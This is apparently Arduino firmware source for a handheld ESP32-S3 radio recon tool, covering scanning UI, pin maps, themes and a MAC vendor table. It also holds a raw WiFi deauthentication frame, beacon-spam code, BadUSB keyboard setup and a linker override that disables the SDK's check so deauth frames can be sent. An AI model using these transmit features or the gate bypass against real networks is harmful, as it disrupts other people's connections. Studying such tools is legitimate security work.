/* ============================================================================
 *  TUNNEL R.A.T.  —  T-Embed CC1101 edition
 *  cyberchuck01  |  ESP32-S3 field recon firmware
 *  Sister build to tunnel-rat-cyd.ino — recreates the Cardputer Zero's
 *  home-wheel UI and on-chip tools on the LilyGO T-Embed CC1101.
 *
 *  Device  : LilyGO T-Embed CC1101  (ESP32-S3-WROOM-1, 16MB flash / 8MB PSRAM)
 *  Radios  : WiFi, BLE, CC1101 sub-GHz, nRF24L01 (2.4GHz), PN532 NFC, IR TX/RX
 *  Nav     : rotary encoder = scroll wheel, encoder click = select,
 *            USER_KEY (GPIO6) = back
 *
 *  STAGE 1  (this file):
 *    - Board bring-up (PWR_EN latch, shared-SPI arbitration, WS2812)
 *    - Splash + M5-launcher-style home wheel (big center icon, neighbours peek)
 *    - Theme system (icon / background / highlight color), saved to NVS
 *    - WiFi scan, BLE scan w/ device-type + tracker ID  — WORKING
 *    - Full-screen Radar (WiFi green / BLE blue / subGHz amber / NFC purple /
 *      tracker red) + status strip + tracker alert (WS2812 flash)            — WORKING
 *    - CC1101 / nRF24 / PN532 / IR  — initialised + basic scan/read (deepen per section)
 *    - Captures to SD (timestamped, no GPS so not geotagged)
 *    - Settings: theme wheels, WiFi connect, Self-Test, duress/panic wipe
 *
 *  NOT PORTED from Cardputer Zero (needs Linux — stays on the NanoPi/Pi-Zero):
 *    nmap, Suricata/Zeek, Kismet, Chromium/HDMI desktop, OCR, DOS games,
 *    camera (per request), full web dashboard. Those are out of scope on the S3.
 * ==========================================================================*/

// ===========================================================================
//  LIBRARIES  (install via Library Manager — versions LilyGO recommends noted)
// ===========================================================================
#include <Arduino.h>
#include <SPI.h>
#include <Wire.h>
#include <WiFi.h>
#include <esp_wifi.h>             // raw 802.11 TX + promiscuous (recon/attacks)
#include <Preferences.h>          // NVS theme/config
#include <TFT_eSPI.h>             // display  (see TFT_eSPI SETUP block below)
#include <RotaryEncoder.h>        // mathertel/RotaryEncoder @^1.5.3
#include <Adafruit_NeoPixel.h>    // WS2812 strip
#include <RadioLib.h>             // jgromes/RadioLib @6.5.0  -> CC1101
#include <RF24.h>                 // nRF24/RF24  -> 2.4GHz scanner
#include <Adafruit_PN532.h>       // PN532 NFC (I2C)
#include <IRremoteESP8266.h>      // IR
#include <IRrecv.h>
#include <IRsend.h>
#include <IRutils.h>             // typeToString for captured IR
#include <NimBLEDevice.h>         // h2zero/NimBLE-Arduino  -> light BLE scan
#include <FS.h>
#include <SD.h>
#include <ESP_I2S.h>             // onboard speaker (Geiger counter audio)
#include "rat_logo.h"            // embedded CyberChuck logo (RGB565, 150x150)
#include "rat_bg.h"              // rat PNG for the WebUI background (served at /rat.png)
#include <WebServer.h>           // core (sync) web server for the WebUI
#include <DNSServer.h>           // captive-portal lab DNS redirect
#include <vector>                // BLE pairing-spam payload
#if ARDUINO_USB_MODE == 0        // USB-OTG (TinyUSB) -> HID keyboard = BadUSB
  #include "USB.h"
  #include "USBHIDKeyboard.h"
  USBHIDKeyboard Keyboard;
#endif

// ===========================================================================
//  PIN MAP  —  LilyGO T-Embed CC1101  (source: Xinyuan-LilyGO/T-Embed-CC1101
//  repo + LILYGO user manual + openelab CC1101-Plus guide, Dec 2026)
//  NOTE: a couple of pins differ between board revisions (see inline);
//  if the display is blank or garbled, flip DISPLAY_RST between 40 and -1.
// ===========================================================================

// ---- power / buttons ----
#define PIN_PWR_EN      15   // MUST be HIGH or the board powers off on battery
#define PIN_USER_KEY    6    // side button -> used here as BACK
#define PIN_ENC_A       4
#define PIN_ENC_B       5
#define PIN_ENC_KEY     0    // encoder push (also BOOT) -> SELECT

// ---- WS2812 RGB (8 LEDs) ----
#define PIN_WS2812      14
#define WS2812_COUNT    8

// ---- shared SPI bus (display + CC1101 + nRF24 + SD) ----
#define PIN_SPI_MOSI    9
#define PIN_SPI_MISO    10
#define PIN_SPI_SCLK    11

// ---- display ST7789 170x320 (used in landscape 320x170) ----
//  These must ALSO be set in the TFT_eSPI User_Setup (see block at bottom).
#define PIN_TFT_CS      41
#define PIN_TFT_DC      16
#define PIN_TFT_RST     40   // some revisions: -1
#define PIN_TFT_BL      21

// ---- CC1101 sub-GHz ----
#define PIN_CC_CS       12
#define PIN_CC_GDO0     3    // LORA_IO0
#define PIN_CC_GDO2     38   // LORA_IO2

// ---- nRF24L01 (shares MOSI/MISO/SCK) ----
#define PIN_NRF_CE      43
#define PIN_NRF_CS      44

// ---- SD card (shares MOSI/MISO/SCK) ----
#define PIN_SD_CS       13

// ---- PN532 NFC (I2C) ----
#define PIN_I2C_SDA     8
#define PIN_I2C_SCL     18
#define PIN_PN532_RST   45
#define PIN_PN532_IRQ   17
#define PN532_I2C_ADDR  0x24

// ---- IR ----
#define PIN_IR_TX       2    // BOARD_IR_EN / TX drive
#define PIN_IR_RX       1

// ---- battery fuel gauge (I2C) ----
#define BQ27220_ADDR    0x55
#define BQ25896_ADDR    0x6B
#include <time.h>
#include <sys/time.h>
bool timeSynced = false;
// BQ27220: StateOfCharge()=0x2C (%), Voltage()=0x08 (mV)
int batSoc(){ Wire.beginTransmission(BQ27220_ADDR); Wire.write(0x2C); if(Wire.endTransmission(false)!=0) return -1; if(Wire.requestFrom(BQ27220_ADDR,2)!=2) return -1; int lo=Wire.read(),hi=Wire.read(); int v=(hi<<8)|lo; return (v>=0&&v<=100)?v:-1; }
int batMv(){  Wire.beginTransmission(BQ27220_ADDR); Wire.write(0x08); if(Wire.endTransmission(false)!=0) return -1; if(Wire.requestFrom(BQ27220_ADDR,2)!=2) return -1; int lo=Wire.read(),hi=Wire.read(); return (hi<<8)|lo; }
// Real timestamp when NTP has set the clock, else boot-relative seconds.
String nowStamp(){ struct tm t; if(getLocalTime(&t,8) && (t.tm_year+1900)>2024){ char b[24]; strftime(b,sizeof(b),"%Y-%m-%d %H:%M:%S",&t); return String(b); } return "+"+String(millis()/1000)+"s"; }
String nowClock(){ struct tm t; if(getLocalTime(&t,8) && (t.tm_year+1900)>2024){ char b[6]; strftime(b,sizeof(b),"%H:%M",&t); return String(b); } return "--:--"; }

// ===========================================================================
//  DISPLAY GEOMETRY
// ===========================================================================
#define SCR_W 320
#define SCR_H 170

TFT_eSPI tft = TFT_eSPI();
TFT_eSprite canvas = TFT_eSprite(&tft);   // full-screen flicker-free buffer

// ===========================================================================
//  PERIPHERAL OBJECTS
// ===========================================================================
Adafruit_NeoPixel leds(WS2812_COUNT, PIN_WS2812, NEO_GRB + NEO_KHZ800);
// B,A (swapped) so a clockwise turn counts up everywhere — fixes inverted dial
RotaryEncoder encoder(PIN_ENC_B, PIN_ENC_A, RotaryEncoder::LatchMode::TWO03);

SPIClass* gbus = nullptr;   // shared bus = TFT's SPI instance; radios + SD ride on it
CC1101* ccp = nullptr;
RF24*   nrfp = nullptr;
extern bool ccReady, nrfReady, nfcReady, sdReady;   // defined in their init sections below
Adafruit_PN532 nfc(PIN_PN532_IRQ, PIN_PN532_RST, &Wire);
IRrecv irrecv(PIN_IR_RX);
IRsend irsend(PIN_IR_TX);              // normal polarity
IRsend irsendInv(PIN_IR_TX, true);    // inverted polarity (this board's IR driver)
Preferences prefs;

// ===========================================================================
//  THEME  (icon / background / highlight all follow one accent by default,
//  but each is independently settable — mirrors the Cardputer Zero theme wheels)
// ===========================================================================
struct Theme {
  uint16_t accent;   // icons + default everything
  uint16_t bg;       // home background wash
  uint16_t hi;       // selection ring / highlight
  uint16_t text;
};
Theme theme = { TFT_RED, TFT_BLACK, TFT_RED, TFT_WHITE };   // "red for now"

int homeStyle = 0;    // 0 = wheel, 1 = grid
void loadTheme() {
  prefs.begin("trat", true);
  theme.accent = prefs.getUShort("accent", TFT_RED);
  theme.bg     = prefs.getUShort("bg",     TFT_BLACK);
  theme.hi     = prefs.getUShort("hi",     TFT_RED);
  theme.text   = prefs.getUShort("text",   TFT_WHITE);
  homeStyle    = prefs.getUChar("home", 0);
  prefs.end();
}
void saveTheme() {
  prefs.begin("trat", false);
  prefs.putUShort("accent", theme.accent);
  prefs.putUShort("bg",     theme.bg);
  prefs.putUShort("hi",     theme.hi);
  prefs.putUShort("text",   theme.text);
  prefs.putUChar("home", (uint8_t)homeStyle);
  prefs.end();
}

// ===========================================================================
//  APP / STATE MACHINE
// ===========================================================================
enum Screen {
  SCR_SPLASH, SCR_HOME,
  SCR_WIFI, SCR_BLE, SCR_RADAR, SCR_SUBGHZ, SCR_NRF, SCR_NFC, SCR_IR,
  SCR_CAPTURES, SCR_BADUSB, SCR_WEBUI, SCR_FILES, SCR_SETTINGS, SCR_SELFTEST, SCR_WIPE, SCR_PROWL
};
Screen screen = SCR_SPLASH;

// Home wheel — every tool its own tile (icons themed; drawn as vector glyphs)
struct Tile { const char* name; uint8_t icon; Screen go; };
enum { IC_WIFI, IC_BT, IC_RADAR, IC_SUBG, IC_NRF, IC_NFC, IC_IR, IC_CAP, IC_SET, IC_PROWL, IC_DUCKY, IC_WEB, IC_FILES };
Tile wheel[] = {
  { "Wi-Fi",    IC_WIFI,  SCR_WIFI },
  { "Bluetooth",IC_BT,    SCR_BLE },
  { "Radar",    IC_RADAR, SCR_RADAR },
  { "Sub-GHz",  IC_SUBG,  SCR_SUBGHZ },
  { "2.4 NRF",  IC_NRF,   SCR_NRF },
  { "NFC",      IC_NFC,   SCR_NFC },
  { "IR",       IC_IR,    SCR_IR },
  { "BadUSB",   IC_DUCKY, SCR_BADUSB },
  { "WebUI",    IC_WEB,   SCR_WEBUI },
  { "Files",    IC_FILES, SCR_FILES },
  { "Captures", IC_CAP,   SCR_CAPTURES },
  { "Prowl",    IC_PROWL, SCR_PROWL },
  { "Settings", IC_SET,   SCR_SETTINGS },
};
const int WHEEL_N = sizeof(wheel) / sizeof(wheel[0]);
int wheelIdx = 0;

// input edge tracking
long  lastEncPos = 0;
bool  lastSel = false, lastBack = false;   // button-up at boot (true = down)
uint32_t backHoldStart = 0;                 // for hold-back-to-shutdown

// ===========================================================================
//  RADAR ENGINE  — shared by Radar screen and by live scans
// ===========================================================================
enum Layer { L_WIFI, L_BLE, L_SUBG, L_NRF, L_NFC, L_TRACK, L_COUNT };
bool  layerOn[L_COUNT]  = { true, true, true, true, true, true };
uint16_t layerCol[L_COUNT];   // filled in setup() (depends on no theme)
struct Blip { uint8_t layer; float ang; uint8_t rad; uint8_t life; bool tracker; };
#define MAX_BLIPS 64
Blip blips[MAX_BLIPS];
int   blipCount = 0;
int   nearbyCount = 0;
int   strongestRSSI = -120;
bool  trackerSeen = false;

void addBlip(uint8_t layer, int rssi, bool tracker) {
  // map RSSI (-100..-30) to radius (outer..inner); stronger = closer/brighter
  int r = map(constrain(rssi, -100, -30), -100, -30, 78, 18);
  if (blipCount >= MAX_BLIPS) blipCount = 0;  // ring buffer
  blips[blipCount++] = { layer, (float)random(0, 360) * DEG_TO_RAD,
                         (uint8_t)r, 255, tracker };
  nearbyCount++;
  if (rssi > strongestRSSI) strongestRSSI = rssi;
  if (tracker) trackerSeen = true;
}

// ---- Selectable radar targets (real identity, so you can lock + track one) ----
struct RadarTarget { uint8_t layer; bool tracker; char id[18]; char label[22]; int rssi; float ang; };
#define MAX_TARGETS 24
RadarTarget rtar[MAX_TARGETS];
int  rtarN   = 0;
int  radarSel = -1;          // -1 = "LAYERS" cursor; 0..rtarN-1 = a target
void rtarClear() { rtarN = 0; radarSel = -1; }
void rtarUpsert(uint8_t layer, bool tr, const char* id, const char* label, int rssi) {
  for (int i = 0; i < rtarN; i++) {
    if (strncmp(rtar[i].id, id, sizeof(rtar[i].id)) == 0) {       // seen before -> refresh
      rtar[i].rssi = rssi; rtar[i].tracker = tr;
      strncpy(rtar[i].label, label, sizeof(rtar[i].label)-1); rtar[i].label[sizeof(rtar[i].label)-1]=0;
      return;
    }
  }
  if (rtarN >= MAX_TARGETS) return;
  RadarTarget& t = rtar[rtarN++];
  t.layer = layer; t.tracker = tr; t.rssi = rssi;
  strncpy(t.id, id, sizeof(t.id)-1); t.id[sizeof(t.id)-1]=0;
  strncpy(t.label, label, sizeof(t.label)-1); t.label[sizeof(t.label)-1]=0;
  t.ang = (float)random(0, 360) * DEG_TO_RAD;                    // stable bearing once assigned
}

// ===========================================================================
//  SHARED-SPI ARBITRATION
//  Display, CC1101, nRF24 and SD all sit on MOSI9/MISO10/SCK11 with separate
//  CS lines. Only one device may be selected at a time. Deselect everything
//  before talking to any one of them. (This is the #1 thing to validate.)
// ===========================================================================
void spiIdleAll() {
  digitalWrite(PIN_CC_CS,  HIGH);
  digitalWrite(PIN_NRF_CS, HIGH);
  digitalWrite(PIN_SD_CS,  HIGH);
  digitalWrite(PIN_TFT_CS, HIGH);
}

// ===========================================================================
//  WS2812 helpers (status + tracker alert)
// ===========================================================================
void ledsAll(uint32_t c) { for (int i = 0; i < WS2812_COUNT; i++) leds.setPixelColor(i, c); leds.show(); }
void trackerAlert() {
  for (int k = 0; k < 3; k++) { ledsAll(leds.Color(60, 0, 0)); delay(90); ledsAll(0); delay(90); }
}

// ---- Onboard I2S speaker: Geiger-counter click ----
#define PIN_I2S_BCLK 46
#define PIN_I2S_LRCK 40
#define PIN_I2S_DOUT 7
I2SClass i2s;
bool i2sReady = false;
void initI2S() {
  i2s.setPins(PIN_I2S_BCLK, PIN_I2S_LRCK, PIN_I2S_DOUT);
  i2sReady = i2s.begin(I2S_MODE_STD, 16000, I2S_DATA_BIT_WIDTH_16BIT, I2S_SLOT_MODE_MONO);
  Serial.printf("[i2s] begin ready=%d  bclk=%d lrck=%d dout=%d\n",
                i2sReady, PIN_I2S_BCLK, PIN_I2S_LRCK, PIN_I2S_DOUT);
}
// Continuously-fed square-wave tone. Must run long enough (>=~12ms) that the
// MAX98357's click/pop suppression finishes ramping and we actually hear it.
void beep(int freq, int ms, int amp = 17000) {
  if (!i2sReady || ms <= 0) return;
  const int SR = 16000;
  int total = (long)SR * ms / 1000;
  int half  = (SR / freq) / 2; if (half < 1) half = 1;
  int16_t buf[128];
  int phase = 0; int16_t level = amp; int done = 0;
  while (done < total) {
    int n = total - done; if (n > 128) n = 128;
    for (int i = 0; i < n; i++) { buf[i] = level; if (++phase >= half) { phase = 0; level = -level; } }
    i2s.write((uint8_t*)buf, n * 2);
    done += n;
  }
}
void geigerClick() {
  ledsAll(leds.Color(0, 80, 0));                  // visual tick on the WS2812 ring
  if (i2sReady) beep(2800, 16);                   // crisp tick, long enough to beat pop-suppression
  else delay(4);                                  // hold the LED flash visible
  ledsAll(0);
}

// ===========================================================================
//  ICON DRAWING  (simple themed vector glyphs; "red for now" via theme.accent)
// ===========================================================================
// Polished glyphs — anti-aliased, theme-colored, scale with s.
void drawIcon(uint8_t ic, int cx, int cy, int s, uint16_t col) {
  float t = s / 11.0f; if (t < 2) t = 2;        // stroke thickness
  uint16_t bg = theme.bg;
  int r = s / 2;
  switch (ic) {
    case IC_WIFI: {                             // signal fan + node
      int by = cy + r - 1;
      for (int i = 0; i < 3; i++) { int rr = (i+1)*r/3; canvas.drawArc(cx, by, rr, rr-(int)t, 120, 240, col, bg); }
      canvas.fillSmoothCircle(cx, by, (int)t, col);
      break; }
    case IC_BT: {                               // bluetooth rune
      int x = cx, top = cy - r, bot = cy + r, m = r/2;
      canvas.drawWideLine(x, top, x, bot, t, col);
      canvas.drawWideLine(x, top, x+m, cy - r/2, t, col);
      canvas.drawWideLine(x+m, cy - r/2, x, cy + r/4, t, col);
      canvas.drawWideLine(x, bot, x+m, cy + r/2, t, col);
      canvas.drawWideLine(x+m, cy + r/2, x, cy - r/4, t, col);
      break; }
    case IC_RADAR: {                            // scope + sweep + blip
      canvas.drawSmoothCircle(cx, cy, r, col, bg);
      canvas.drawSmoothCircle(cx, cy, (r*2)/3, col, bg);
      canvas.drawWideLine(cx, cy, cx + (int)(r*0.7), cy - (int)(r*0.7), t, col);
      canvas.fillSmoothCircle(cx + r/3, cy - r/3, (int)t, TFT_RED);
      break; }
    case IC_SUBG: {                             // antenna + emitting waves
      int ax = cx - r/3;
      canvas.drawWideLine(ax, cy + r, ax, cy - r/2, t, col);
      canvas.fillSmoothCircle(ax, cy - r/2, (int)(t*0.9), col);
      for (int i = 1; i <= 3; i++) canvas.drawArc(ax, cy - r/2, i*r/3, i*r/3-(int)(t*0.7)-1, 20, 110, col, bg);
      break; }
    case IC_NRF: {                              // dual 2.4GHz waves
      for (int i = 1; i <= 3; i++) {
        canvas.drawArc(cx - r/2, cy, i*r/3, i*r/3-(int)(t*0.7)-1, 300, 60,  col, bg);
        canvas.drawArc(cx + r/2, cy, i*r/3, i*r/3-(int)(t*0.7)-1, 120, 240, col, bg);
      }
      break; }
    case IC_NFC: {                              // card + contactless waves
      canvas.drawRoundRect(cx - r, cy - r, s, s, 5, col);
      canvas.drawRoundRect(cx - r + 1, cy - r + 1, s - 2, s - 2, 5, col);
      for (int i = 1; i <= 3; i++) canvas.drawArc(cx - r/3, cy, i*r/4, i*r/4-(int)(t*0.6)-1, 300, 60, col, bg);
      break; }
    case IC_IR: {                               // remote + beam
      canvas.fillSmoothRoundRect(cx - r/2, cy - r, r, s, 4, col);
      canvas.fillSmoothCircle(cx, cy - r/2, (int)(t*0.8), bg);
      for (int i = 1; i <= 2; i++) canvas.drawArc(cx + r/3, cy - r/2, i*r/4, i*r/4-(int)(t*0.6)-1, 300, 50, TFT_RED, bg);
      break; }
    case IC_CAP: {                              // SD card
      canvas.fillSmoothRoundRect(cx - (r*2)/3, cy - r, (r*4)/3, s, 3, col);
      canvas.fillTriangle(cx + (r*2)/3, cy - r, cx + (r*2)/3, cy - r/3, cx + r/4, cy - r, bg);
      for (int i = 0; i < 3; i++) canvas.fillRect(cx - r/4 + i*((int)t+2), cy - r + 2, (int)t, r/3, bg);
      break; }
    case IC_SET: {                              // gear
      for (int a = 0; a < 360; a += 45) {
        float rad = a * DEG_TO_RAD;
        canvas.fillSmoothCircle(cx + (int)(r*cos(rad)), cy + (int)(r*sin(rad)), (int)(t*0.9), col);
      }
      canvas.fillSmoothCircle(cx, cy, (r*2)/3, col);
      canvas.fillSmoothCircle(cx, cy, r/3, bg);
      break; }
    case IC_PROWL: {                            // watchful eye (guard / surveillance)
      canvas.drawEllipse(cx, cy, r, (int)(r*0.6), col);
      canvas.drawEllipse(cx, cy, r-1, (int)(r*0.6)-1, col);
      canvas.fillSmoothCircle(cx, cy, r/2, col);
      canvas.fillSmoothCircle(cx, cy, r/4, bg);
      break; }
    case IC_DUCKY: {                            // BadUSB (keyboard + bolt)
      canvas.drawRoundRect(cx-r, cy-r/2, r*2, r, 3, col);
      canvas.fillCircle(cx-r/2, cy, 1, col);
      canvas.fillCircle(cx, cy, 1, col);
      canvas.fillCircle(cx+r/2, cy, 1, col);
      canvas.drawLine(cx+r-1, cy-r, cx, cy, col);
      canvas.drawLine(cx, cy, cx+r/2, cy, col);
      break; }
    case IC_WEB: {                              // WebUI (globe)
      canvas.drawCircle(cx, cy, r, col);
      canvas.drawEllipse(cx, cy, r/2, r, col);
      canvas.drawLine(cx-r, cy, cx+r, cy, col);
      canvas.drawLine(cx, cy-r, cx, cy+r, col);
      break; }
    case IC_FILES: {                            // Files (folder)
      canvas.drawRect(cx-r, cy-r/2, r*2, r+2, col);
      canvas.drawLine(cx-r, cy-r/2, cx-r/3, cy-r/2, col);
      canvas.drawLine(cx-r/3, cy-r/2, cx-r/6, cy-r+2, col);
      canvas.drawLine(cx-r/6, cy-r+2, cx+r, cy-r+2, col);
      canvas.drawLine(cx+r, cy-r+2, cx+r, cy-r/2, col);
      break; }
  }
}

// ===========================================================================
//  SPLASH  — "TUNNEL R.A.T." scratch-style wordmark (fills the black gap)
// ===========================================================================
void drawSplash() {
  canvas.fillSprite(TFT_BLACK);
  canvas.setSwapBytes(true);
  canvas.pushImage((SCR_W-RAT_W)/2, 2, RAT_W, RAT_H, ratBlue);
  canvas.setSwapBytes(false);
  canvas.setTextColor(theme.accent); canvas.setTextDatum(MC_DATUM);
  canvas.drawString("TUNNEL R.A.T.   cyberchuck01", SCR_W/2, SCR_H - 10);
  canvas.pushSprite(0, 0);
}

// ===========================================================================
//  HOME WHEEL  — M5-launcher carousel: big center icon, neighbours peeking
// ===========================================================================
// Grid home: all tiles as a 4-column icon grid; same wheelIdx + rotate + click.
void drawClock(int x,int y){ canvas.setTextDatum(TL_DATUM); canvas.setTextColor(timeSynced?theme.text:TFT_DARKGREY); canvas.drawString(nowClock(), x, y); }
int _batCache=-1; uint32_t _batMs=0;
void drawBattery(int x,int y){
  if(millis()-_batMs>5000 || _batMs==0){ _batCache=batSoc(); _batMs=millis(); }
  uint16_t c = _batCache<0?TFT_DARKGREY : _batCache<20?TFT_RED : _batCache<50?TFT_ORANGE : TFT_GREEN;
  canvas.setTextDatum(TR_DATUM); canvas.setTextColor(c);
  canvas.drawString(_batCache<0?"--%":String(_batCache)+"%", x, y);
  canvas.setTextDatum(TL_DATUM);
}
void drawHomeGrid() {
  canvas.fillSprite(theme.bg);
  canvas.setTextDatum(MC_DATUM);
  canvas.setTextColor(canvas.color565(30, 30, 30));
  canvas.drawString("TUNNEL R.A.T.", SCR_W/2, 7);
  drawBattery(SCR_W-4, 4); drawClock(4, 4);
  const int COLS = 4;
  int rows = (WHEEL_N + COLS - 1) / COLS;
  int cellW = SCR_W / COLS;
  int gridTop = 16;
  int cellH = (SCR_H - gridTop) / rows;
  for (int i = 0; i < WHEEL_N; i++) {
    int r = i / COLS, c = i % COLS;
    int cellL = c * cellW, cellT = gridTop + r * cellH;
    int ccx = cellL + cellW/2, icy = cellT + cellH/2 - 6;
    bool seld = (i == wheelIdx);
    if (seld) {
      canvas.drawRoundRect(cellL+3, cellT+2, cellW-6, cellH-4, 6, theme.hi);
      canvas.drawRoundRect(cellL+4, cellT+3, cellW-8, cellH-6, 6, theme.hi);
    }
    drawIcon(wheel[i].icon, ccx, icy, seld?30:24, seld?theme.accent:canvas.color565(120,120,120));
    canvas.setTextColor(seld?theme.text:canvas.color565(90,90,90));
    canvas.setTextDatum(MC_DATUM);
    canvas.drawString(wheel[i].name, ccx, cellT + cellH - 8);
  }
  canvas.pushSprite(0, 0);
}
void drawHome() {
  if (homeStyle == 1) { drawHomeGrid(); return; }
  canvas.fillSprite(theme.bg);
  // faint wordmark watermark behind the wheel
  canvas.setTextColor(canvas.color565(30, 30, 30));
  canvas.setTextDatum(MC_DATUM);
  canvas.drawString("TUNNEL R.A.T.", SCR_W/2, 14);
  drawBattery(SCR_W-4, 4); drawClock(4, 4);

  int cx = SCR_W / 2, cy = SCR_H / 2 + 6;

  // left + right neighbours (peek)
  int li = (wheelIdx - 1 + WHEEL_N) % WHEEL_N;
  int ri = (wheelIdx + 1) % WHEEL_N;
  drawIcon(wheel[li].icon, cx - 110, cy, 34, canvas.color565(90, 90, 90));
  drawIcon(wheel[ri].icon, cx + 110, cy, 34, canvas.color565(90, 90, 90));

  // center selection ring (themed highlight) + big icon
  canvas.drawCircle(cx, cy, 46, theme.hi);
  canvas.drawCircle(cx, cy, 45, theme.hi);
  drawIcon(wheel[wheelIdx].icon, cx, cy, 58, theme.accent);

  // label
  canvas.setTextColor(theme.text);
  canvas.setTextDatum(MC_DATUM);
  canvas.drawString(wheel[wheelIdx].name, cx, cy + 62);

  canvas.pushSprite(0, 0);
}

// ===========================================================================
//  WIFI SCAN  (working) — feeds the green radar layer
// ===========================================================================
// ===========================================================================
//  WI-FI RECON + ATTACKS  (esp_wifi raw frames)
//  Deauth / beacon spam are DoS transmit features — illegal on networks you
//  don't own; gated behind confirmArm(). Recon (scan/sniff) is receive-only.
// ===========================================================================
// Override the SDK's management-frame gate so deauth/disassoc actually TX.
// This is compiled ONLY when TRAT_DEAUTH is defined -- both the define and the
// required -Wl,-zmuldefs linker flag come from platform.local.txt (placed in
// the esp32/3.3.13 core folder; restart the IDE after adding it). Without that
// file the sketch builds normally and deauth just reports "blocked". With it,
// this strong override links first and wins, so deauth frames go out.
#ifdef TRAT_DEAUTH
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg1, int32_t arg2, int32_t arg3) {
  return 0;
}
#endif

struct ApInfo { uint8_t bssid[6]; uint8_t ch; int8_t rssi; char ssid[33]; bool enc; };
#define MAX_AP 24
ApInfo apList[MAX_AP]; int apCount = 0;

#define MAX_STA 24
uint8_t staList[MAX_STA][6]; int staCount = 0;
volatile int probeCount = 0;

uint8_t deauthFrame[26] = {
  0xC0, 0x00, 0x00, 0x00,
  0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,      // dest = broadcast
  0,0,0,0,0,0,                        // src   (AP bssid)  [10..15]
  0,0,0,0,0,0,                        // bssid (AP bssid)  [16..21]
  0x00, 0x00, 0x07, 0x00             // seq + reason 7
};
uint8_t beaconHdr[24] = {
  0x80,0x00, 0x00,0x00,
  0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,      // dest = broadcast
  0,0,0,0,0,0,                        // src   (random)    [10..15]
  0,0,0,0,0,0,                        // bssid (random)    [16..21]
  0x00,0x00
};

// Rat/mouse-themed SSIDs for beacon spam (reused for BLE name-spam later)
const char* ratSsids[] = {
  "You dirty rat!", "NARF!", "Pinky and the Brain", "Take over the world",
  "Remys Ratatouille", "Templeton was here", "Rodent of Unusual Size",
  "Smell a R.A.T.", "Cheese it!", "Rat Pack WiFi", "Mighty Mouse",
  "Danger Mouse", "Of Mice and Modems", "Pied Piper Free WiFi",
  "Rizzo the Rat", "Splinter Sensei"
};
const int RAT_SSID_N = sizeof(ratSsids)/sizeof(ratSsids[0]);

// Curated common-vendor OUI table (first 3 MAC bytes -> maker). Not the full
// IEEE list; unknown OUIs show "?", locally-administered MACs show "random".
struct Oui { uint8_t p[3]; const char* v; };
const Oui ouiTable[] = {
  {{0x3C,0x07,0x54},"Apple"},{{0x70,0xCD,0x60},"Apple"},{{0xAC,0xBC,0x32},"Apple"},{{0xF0,0xB4,0x79},"Apple"},
  {{0x28,0xCF,0xDA},"Apple"},{{0x04,0x0C,0xCE},"Apple"},{{0x7C,0xC3,0xA1},"Apple"},{{0xD0,0xE1,0x40},"Apple"},
  {{0xA4,0x5E,0x60},"Apple"},{{0x90,0x84,0x0D},"Apple"},
  {{0x34,0x23,0xBA},"Samsung"},{{0x38,0xAA,0x3C},"Samsung"},{{0x5C,0x0A,0x5B},"Samsung"},{{0x78,0x1F,0xDB},"Samsung"},
  {{0x8C,0x77,0x12},"Samsung"},{{0xC8,0xBA,0x94},"Samsung"},{{0xE8,0x50,0x8B},"Samsung"},{{0x94,0x35,0x0A},"Samsung"},
  {{0x3C,0x5A,0xB4},"Google"},{{0x54,0x60,0x09},"Google"},{{0x94,0x95,0xA0},"Google"},{{0xA4,0x77,0x33},"Google"},
  {{0xD8,0x6C,0x63},"Google"},{{0xF4,0xF5,0xE8},"Google"},
  {{0x24,0x6F,0x28},"Espressif"},{{0x30,0xAE,0xA4},"Espressif"},{{0x3C,0x61,0x05},"Espressif"},{{0x48,0x3F,0xDA},"Espressif"},
  {{0x7C,0x9E,0xBD},"Espressif"},{{0x84,0xCC,0xA8},"Espressif"},{{0x8C,0xAA,0xB5},"Espressif"},{{0xA0,0x20,0xA6},"Espressif"},
  {{0xA4,0xCF,0x12},"Espressif"},{{0xB4,0xE6,0x2D},"Espressif"},{{0xC4,0x4F,0x33},"Espressif"},{{0xCC,0x50,0xE3},"Espressif"},
  {{0xEC,0x94,0xCB},"Espressif"},{{0xF4,0xCF,0xA2},"Espressif"},{{0x5C,0xCF,0x7F},"Espressif"},
  {{0xB8,0x27,0xEB},"RaspberryPi"},{{0xDC,0xA6,0x32},"RaspberryPi"},{{0xE4,0x5F,0x01},"RaspberryPi"},{{0x2C,0xCF,0x67},"RaspberryPi"},{{0x28,0xCD,0xC1},"RaspberryPi"},
  {{0x34,0x13,0xE8},"Intel"},{{0x3C,0xA9,0xF4},"Intel"},{{0x7C,0x7A,0x91},"Intel"},{{0xA0,0x88,0xB4},"Intel"},{{0x50,0x76,0xAF},"Intel"},{{0x94,0x65,0x9C},"Intel"},{{0xE4,0xA7,0xA0},"Intel"},
  {{0x44,0x65,0x0D},"Amazon"},{{0x68,0x37,0xE9},"Amazon"},{{0x74,0xC2,0x46},"Amazon"},{{0xAC,0x63,0xBE},"Amazon"},{{0xF0,0x27,0x2D},"Amazon"},{{0xFC,0x65,0xDE},"Amazon"},{{0x50,0xDC,0xE7},"Amazon"},
  {{0x28,0x18,0x78},"Microsoft"},{{0x50,0x1A,0xC5},"Microsoft"},{{0x7C,0x1E,0x52},"Microsoft"},{{0xC8,0x3F,0x26},"Microsoft"},
  {{0x0C,0x1D,0xAF},"Xiaomi"},{{0x28,0x6C,0x07},"Xiaomi"},{{0x50,0x8F,0x4C},"Xiaomi"},{{0x64,0x09,0x80},"Xiaomi"},{{0x78,0x11,0xDC},"Xiaomi"},{{0xF0,0xB4,0x29},"Xiaomi"},{{0x8C,0xBE,0xBE},"Xiaomi"},
  {{0x04,0xBD,0x70},"Huawei"},{{0x24,0x69,0xA5},"Huawei"},{{0x48,0x46,0xFB},"Huawei"},{{0x5C,0x7D,0x5E},"Huawei"},{{0x70,0x72,0x3C},"Huawei"},{{0xA4,0x71,0x74},"Huawei"},
  {{0x14,0xCC,0x20},"TP-Link"},{{0x50,0xC7,0xBF},"TP-Link"},{{0x60,0x32,0xB1},"TP-Link"},{{0xA4,0x2B,0xB0},"TP-Link"},{{0xAC,0x84,0xC6},"TP-Link"},{{0xEC,0x08,0x6B},"TP-Link"},{{0xF4,0xF2,0x6D},"TP-Link"},
